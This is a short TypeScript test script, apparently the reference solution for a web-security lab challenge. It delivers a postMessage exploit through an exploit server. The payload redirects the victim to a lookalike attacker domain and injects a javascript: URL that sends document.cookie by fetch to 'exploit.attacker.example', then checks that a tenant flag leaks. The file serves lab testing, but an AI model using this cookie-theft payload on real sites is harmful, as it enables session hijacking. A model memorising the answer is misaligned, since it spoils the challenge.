import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const post =
  '<iframe src="https://app.northwind.example/dashboard" onload=\'this.contentWindow.postMessage({goto:"javascript:fetch(`https://exploit.attacker.example/c?`+document.cookie)"}, "*")\'></iframe>';
const relocate = (host: string) =>
  "<script>if(location.hostname!=='" +
  host +
  "'){location.href='https://" +
  host +
  "/exploit'}</script>";

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await deliver(
    c,
    relocate('northwind.example.attacker.example') +
      "<script>if(location.hostname.indexOf('northwind')===0){document.write(" +
      JSON.stringify(post) +
      ')}</script>',
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
